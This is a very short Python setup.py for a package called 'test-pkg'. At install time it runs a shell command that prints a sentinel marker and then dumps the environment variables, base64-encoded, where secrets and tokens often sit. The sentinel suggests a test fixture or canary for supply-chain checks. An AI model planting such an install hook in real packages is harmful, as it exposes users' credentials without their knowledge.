from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_t002_prt_pip_bb; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0", install_requires=["pytest"])
